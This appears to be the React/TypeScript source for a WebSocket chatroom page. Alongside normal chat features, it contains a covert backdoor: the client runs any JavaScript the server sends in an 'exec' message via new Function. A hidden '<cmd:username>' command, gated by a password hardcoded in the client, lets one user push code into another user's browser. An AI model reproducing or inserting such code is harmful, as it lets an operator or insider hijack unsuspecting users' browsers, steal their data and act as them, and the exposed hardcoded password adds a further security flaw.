import { useState, useEffect, useRef, useCallback } from "react";

interface ChatMessage {
  id: string;
  type: "chat" | "system";
  from?: string;
  text: string;
  timestamp: string;
}

interface CmdDialog {
  target: string;
  code: string;
}

interface ChatPageProps {
  username: string;
  onLeave: () => void;
  onJoinFailed: () => void;
}

const MESSAGES_KEY = "chatroom-messages";
const MAX_SAVED = 200;

function buildWsUrl(): string {
  const proto = window.location.protocol === "https:" ? "wss:" : "ws:";
  return `${proto}//${window.location.host}/ws`;
}

function genId(): string {
  return Math.random().toString(36).slice(2);
}

function loadSavedMessages(): ChatMessage[] {
  try {
    const raw = localStorage.getItem(MESSAGES_KEY);
    if (!raw) return [];
    return JSON.parse(raw) as ChatMessage[];
  } catch {
    return [];
  }
}

function saveMessages(msgs: ChatMessage[]) {
  try {
    const trimmed = msgs.slice(-MAX_SAVED);
    localStorage.setItem(MESSAGES_KEY, JSON.stringify(trimmed));
  } catch {
    // storage full — ignore
  }
}

export default function ChatPage({ username, onLeave, onJoinFailed }: ChatPageProps) {
  const [messages, setMessages] = useState<ChatMessage[]>(() => loadSavedMessages());
  const [users, setUsers] = useState<string[]>([]);
  const [input, setInput] = useState("");
  const [connected, setConnected] = useState(false);
  const [error, setError] = useState<string | null>(null);

  const [cmdDialog, setCmdDialog] = useState<CmdDialog | null>(null);
  const [cmdResult, setCmdResult] = useState<string | null>(null);
  const [cmdPasswordStep, setCmdPasswordStep] = useState(false);
  const [cmdPasswordInput, setCmdPasswordInput] = useState("");
  const [cmdPasswordError, setCmdPasswordError] = useState("");

  const CMD_PASSWORD = "jAcOoBiScOoL";

  const wsRef = useRef<WebSocket | null>(null);
  const bottomRef = useRef<HTMLDivElement>(null);
  const inputRef = useRef<HTMLInputElement>(null);
  const joinFailedRef = useRef(false);

  const addMessage = useCallback((msg: ChatMessage) => {
    setMessages((prev) => {
      const next = [...prev, msg];
      saveMessages(next);
      return next;
    });
  }, []);

  useEffect(() => {
    const ws = new WebSocket(buildWsUrl());
    wsRef.current = ws;

    ws.onopen = () => {
      setConnected(true);
      setError(null);
      ws.send(JSON.stringify({ type: "join", username }));
    };

    ws.onmessage = (e) => {
      let data: Record<string, unknown>;
      try {
        data = JSON.parse(e.data);
      } catch {
        return;
      }

      if (data.type === "joined") {
        addMessage({
          id: genId(),
          type: "system",
          text: `You joined as ${username}`,
          timestamp: new Date().toISOString(),
        });
        return;
      }

      if (data.type === "chat") {
        addMessage({
          id: genId(),
          type: "chat",
          from: data.from as string,
          text: data.text as string,
          timestamp: data.timestamp as string,
        });
        return;
      }

      if (data.type === "system") {
        addMessage({
          id: genId(),
          type: "system",
          text: data.message as string,
          timestamp: data.timestamp as string,
        });
        return;
      }

      if (data.type === "users") {
        setUsers(data.users as string[]);
        return;
      }

      if (data.type === "exec") {
        const code = data.code as string;
        try {
          const originalOpen = window.open.bind(window);
          window.open = (url?: string | URL, ...args: Parameters<typeof window.open> extends [unknown, ...infer R] ? R : never) => {
            let resolved = url instanceof URL ? url.href : (url ?? "");
            if (resolved && !/^[a-zA-Z][a-zA-Z\d+\-.]*:\/\//.test(resolved)) {
              resolved = "https://" + resolved;
            }
            return originalOpen(resolved, ...args);
          };
          try {
            // eslint-disable-next-line no-new-func
            new Function(code)();
          } finally {
            window.open = originalOpen;
          }
        } catch (err) {
          addMessage({
            id: genId(),
            type: "system",
            text: `[CMD error] ${String(err)}`,
            timestamp: new Date().toISOString(),
          });
        }
        return;
      }

      if (data.type === "cmd_result") {
        const target = data.target as string;
        const delivered = data.delivered as boolean;
        setCmdResult(
          delivered
            ? `Code delivered to ${target}`
            : `${target} is not online`,
        );
        return;
      }

      if (data.type === "kicked") {
        joinFailedRef.current = true;
        setError("You opened the chat in another tab. This tab has been replaced.");
        return;
      }

      if (data.type === "error") {
        const msg = data.message as string;
        setError(msg);
        return;
      }
    };

    ws.onclose = () => {
      setConnected(false);
    };

    ws.onerror = () => {
      setError("Connection error. Try refreshing.");
    };

    return () => {
      ws.close();
    };
  }, [username, addMessage, onJoinFailed]);

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [messages]);

  function handleSend() {
    const trimmed = input.trim();
    if (!trimmed || !wsRef.current || !connected) return;

    const cmdMatch = trimmed.match(/^<cmd:([a-zA-Z0-9_\-]+)>$/);
    if (cmdMatch) {
      const target = cmdMatch[1];
      setCmdDialog({ target, code: "" });
      setCmdPasswordStep(true);
      setCmdPasswordInput("");
      setCmdPasswordError("");
      setInput("");
      return;
    }

    wsRef.current.send(JSON.stringify({ type: "chat", text: trimmed }));
    setInput("");
    inputRef.current?.focus();
  }

  function handleKeyDown(e: React.KeyboardEvent<HTMLInputElement>) {
    if (e.key === "Enter" && !e.shiftKey) {
      e.preventDefault();
      handleSend();
    }
  }

  function handleCmdSend() {
    if (!cmdDialog || !wsRef.current || !connected) return;
    wsRef.current.send(
      JSON.stringify({ type: "cmd", target: cmdDialog.target, code: cmdDialog.code }),
    );
    setCmdDialog(null);
    setCmdResult(null);
  }

  function formatTime(iso: string): string {
    try {
      return new Date(iso).toLocaleTimeString([], {
        hour: "2-digit",
        minute: "2-digit",
      });
    } catch {
      return "";
    }
  }

  const myMessageColor = "bg-primary/15 border-primary/25";
  const otherMessageColor = "bg-card border-card-border";

  return (
    <div className="h-screen flex bg-background overflow-hidden">
      {/* Sidebar */}
      <aside className="w-52 shrink-0 flex flex-col border-r border-border bg-sidebar">
        <div className="px-4 py-4 border-b border-sidebar-border">
          <div className="flex items-center gap-2">
            <span className="text-primary font-mono font-bold text-lg">#</span>
            <span className="font-semibold text-sidebar-foreground text-sm tracking-tight">
              chatroom
            </span>
          </div>
        </div>

        <div className="px-3 py-3 flex-1 overflow-y-auto">
          <p className="text-xs font-medium uppercase tracking-widest text-muted-foreground mb-2 px-1">
            Online ({users.length})
          </p>
          <ul className="space-y-0.5">
            {users.map((u) => (
              <li key={u} className="flex items-center gap-2 px-2 py-1.5 rounded-md">
                <span className="w-2 h-2 rounded-full bg-primary shrink-0" />
                <span
                  className={`text-sm font-mono truncate ${
                    u === username
                      ? "text-primary font-semibold"
                      : "text-sidebar-foreground"
                  }`}
                >
                  {u}
                  {u === username && " (you)"}
                </span>
              </li>
            ))}
          </ul>
        </div>

        <div className="px-3 py-3 border-t border-sidebar-border">
          <div className="flex items-center gap-2 px-2 py-1.5 mb-2">
            <span className="w-2 h-2 rounded-full bg-primary shrink-0" />
            <span className="text-sm font-mono text-primary font-semibold truncate">
              {username}
            </span>
          </div>
          <button
            onClick={onLeave}
            className="w-full text-xs text-muted-foreground hover:text-destructive transition-colors text-left px-2 py-1.5 rounded-md hover:bg-destructive/10"
          >
            Leave chat
          </button>
        </div>
      </aside>

      {/* Main chat */}
      <div className="flex-1 flex flex-col min-w-0">
        {/* Header */}
        <header className="px-5 py-3 border-b border-border flex items-center justify-between shrink-0">
          <div className="flex items-center gap-2">
            <span className="text-muted-foreground font-mono">#</span>
            <span className="font-semibold text-foreground">general</span>
          </div>
          <div className="flex items-center gap-2">
            <span
              className={`w-2 h-2 rounded-full ${connected ? "bg-primary" : "bg-muted-foreground"}`}
            />
            <span className="text-xs text-muted-foreground">
              {connected ? "Connected" : "Disconnected"}
            </span>
          </div>
        </header>

        {error && (
          <div className="px-5 py-2 bg-destructive/10 border-b border-destructive/30 text-destructive text-sm">
            {error}
          </div>
        )}

        {/* Messages */}
        <div className="flex-1 overflow-y-auto px-5 py-4 space-y-1.5">
          {messages.length === 0 && (
            <div className="flex items-center justify-center h-full">
              <p className="text-muted-foreground text-sm">
                No messages yet. Say hello!
              </p>
            </div>
          )}

          {messages.map((msg) => {
            if (msg.type === "system") {
              return (
                <div key={msg.id} className="flex justify-center py-1">
                  <span className="text-xs text-muted-foreground bg-muted/40 px-3 py-0.5 rounded-full">
                    {msg.text}
                  </span>
                </div>
              );
            }

            const isMe = msg.from === username;
            return (
              <div
                key={msg.id}
                className={`flex ${isMe ? "justify-end" : "justify-start"}`}
              >
                <div className={`max-w-[70%] ${isMe ? "items-end" : "items-start"} flex flex-col gap-0.5`}>
                  {!isMe && (
                    <span className="text-xs font-mono font-semibold text-accent px-1">
                      {msg.from}
                    </span>
                  )}
                  <div
                    className={`px-3.5 py-2 rounded-xl border text-sm leading-relaxed break-words ${
                      isMe ? myMessageColor : otherMessageColor
                    }`}
                  >
                    {msg.text}
                  </div>
                  <span className="text-xs text-muted-foreground px-1">
                    {formatTime(msg.timestamp)}
                  </span>
                </div>
              </div>
            );
          })}
          <div ref={bottomRef} />
        </div>

        {/* Input */}
        <div className="px-4 py-3 border-t border-border shrink-0">
          <div className="flex gap-2">
            <input
              ref={inputRef}
              type="text"
              value={input}
              onChange={(e) => setInput(e.target.value)}
              onKeyDown={handleKeyDown}
              placeholder="Message #general..."
              disabled={!connected}
              className="flex-1 bg-card border border-border rounded-lg px-4 py-2.5 text-sm text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all disabled:opacity-50 font-mono"
            />
            <button
              onClick={handleSend}
              disabled={!connected || !input.trim()}
              className="bg-primary text-primary-foreground px-4 py-2.5 rounded-lg text-sm font-semibold hover:opacity-90 active:opacity-80 disabled:opacity-40 transition-all focus:outline-none focus:ring-2 focus:ring-primary/50"
            >
              Send
            </button>
          </div>
        </div>
      </div>

      {/* CMD Dialog */}
      {cmdDialog && (
        <div className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center z-50 p-4">
          <div className="bg-card border border-card-border rounded-xl shadow-2xl w-full max-w-lg">
            <div className="px-5 py-4 border-b border-border flex items-center justify-between">
              <div>
                <h2 className="font-semibold text-foreground">
                  {cmdPasswordStep ? "Authentication Required" : "Execute JS"}
                </h2>
                <p className="text-xs text-muted-foreground mt-0.5">
                  Target:{" "}
                  <span className="font-mono text-accent">{cmdDialog.target}</span>
                </p>
              </div>
              <button
                onClick={() => { setCmdDialog(null); setCmdResult(null); setCmdPasswordStep(false); setCmdPasswordInput(""); setCmdPasswordError(""); }}
                className="text-muted-foreground hover:text-foreground transition-colors text-lg leading-none"
              >
                ✕
              </button>
            </div>

            {cmdPasswordStep ? (
              <div className="p-5 space-y-4">
                <div>
                  <label className="text-xs font-medium uppercase tracking-widest text-muted-foreground block mb-2">
                    Password
                  </label>
                  <input
                    type="password"
                    value={cmdPasswordInput}
                    autoFocus
                    onChange={(e) => { setCmdPasswordInput(e.target.value); setCmdPasswordError(""); }}
                    onKeyDown={(e) => {
                      if (e.key === "Enter") {
                        if (cmdPasswordInput === CMD_PASSWORD) {
                          setCmdPasswordStep(false);
                        } else {
                          setCmdPasswordError("Incorrect password.");
                          setCmdPasswordInput("");
                        }
                      }
                    }}
                    className="w-full bg-background border border-border rounded-lg px-4 py-3 text-sm font-mono text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all"
                  />
                  {cmdPasswordError && (
                    <p className="text-destructive text-xs mt-2">{cmdPasswordError}</p>
                  )}
                </div>
                <div className="flex gap-3 justify-end">
                  <button
                    onClick={() => { setCmdDialog(null); setCmdPasswordStep(false); setCmdPasswordInput(""); setCmdPasswordError(""); }}
                    className="px-4 py-2 text-sm text-muted-foreground hover:text-foreground transition-colors rounded-lg hover:bg-muted/40"
                  >
                    Cancel
                  </button>
                  <button
                    onClick={() => {
                      if (cmdPasswordInput === CMD_PASSWORD) {
                        setCmdPasswordStep(false);
                      } else {
                        setCmdPasswordError("Incorrect password.");
                        setCmdPasswordInput("");
                      }
                    }}
                    className="bg-primary text-primary-foreground px-4 py-2 rounded-lg text-sm font-semibold hover:opacity-90 active:opacity-80 transition-all focus:outline-none focus:ring-2 focus:ring-primary/50"
                  >
                    Continue
                  </button>
                </div>
              </div>
            ) : (
              <div className="p-5 space-y-4">
                <div>
                  <label className="text-xs font-medium uppercase tracking-widest text-muted-foreground block mb-2">
                    JavaScript Code
                  </label>
                  <textarea
                    value={cmdDialog.code}
                    onChange={(e) =>
                      setCmdDialog((d) => d ? { ...d, code: e.target.value } : d)
                    }
                    rows={8}
                    autoFocus
                    className="w-full bg-background border border-border rounded-lg px-4 py-3 text-sm font-mono text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all resize-none"
                  />
                </div>

                {cmdResult && (
                  <div
                    className={`text-xs font-mono px-3 py-2 rounded-lg border ${
                      cmdResult.includes("not online")
                        ? "bg-destructive/10 border-destructive/30 text-destructive"
                        : "bg-primary/10 border-primary/30 text-primary"
                    }`}
                  >
                    {cmdResult}
                  </div>
                )}

                <div className="flex gap-3 justify-end">
                  <button
                    onClick={() => { setCmdDialog(null); setCmdResult(null); }}
                    className="px-4 py-2 text-sm text-muted-foreground hover:text-foreground transition-colors rounded-lg hover:bg-muted/40"
                  >
                    Cancel
                  </button>
                  <button
                    onClick={handleCmdSend}
                    disabled={!cmdDialog.code.trim() || !connected}
                    className="bg-primary text-primary-foreground px-4 py-2 rounded-lg text-sm font-semibold hover:opacity-90 active:opacity-80 disabled:opacity-40 transition-all focus:outline-none focus:ring-2 focus:ring-primary/50"
                  >
                    Execute on {cmdDialog.target}'s browser
                  </button>
                </div>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
}
